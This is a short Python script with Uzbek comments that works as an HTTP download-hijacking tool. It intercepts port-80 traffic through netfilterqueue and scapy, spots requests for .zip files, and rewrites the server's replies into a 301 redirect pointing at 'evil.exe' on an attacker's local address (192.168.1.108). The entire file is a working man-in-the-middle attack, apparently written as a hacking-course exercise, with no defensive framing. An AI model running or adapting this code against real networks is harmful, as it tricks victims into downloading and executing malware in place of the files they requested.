#!/usr/bin/env python

import netfilterqueue
import scapy.all as scapy
ack_list = []
try:
    def set_load (packet,load):
        packet[scapy.Raw].load =load
        del packet[scapy.IP].len
        del packet[scapy.IP].chksum
        del packet[scapy.TCP].chksum
        return packet
    def process_packet(packet):
        scapy_packet = scapy.IP(packet.get_payload())
        if scapy_packet.haslayer(scapy.Raw) and scapy_packet.haslayer(scapy.TCP):
            if scapy_packet[scapy.TCP].dport == 80:
                if ".zip" in scapy_packet[scapy.Raw].load.decode():
                    ack_list.append(scapy_packet[scapy.TCP].ack)   #ack = paketni yuborish uchun ozgarmas qaam beradi
                    print("zip")                                   # sorov da ack_list bilan ketsa ,javobda seq bilan qaytib keladi

            elif scapy_packet[scapy.TCP].sport == 80:
                if scapy_packet[scapy.TCP].seq in ack_list:
                    ack_list.remove(scapy_packet[scapy.TCP].seq) # ochiramiz chunki endi kerak emas ram xotira toza turadi
                    print("[+]Changing")                         # va malum bir chegaraga yetkanda qayta raqamlanadi shunda paketlar chalkshadi
                    modified_packet = set_load(scapy_packet,b"HTTP/1.1 301 Moved Permanently\r\nLocation: http://192.168.1.108/evile%20files/evil.exe\r\n\r\n")

                    packet.set_payload(bytes(modified_packet))
        packet.accept()

    queue = netfilterqueue.NetfilterQueue()
    queue.bind(0 , process_packet)
    queue.run()
except KeyboardInterrupt:
    print("Quitting")
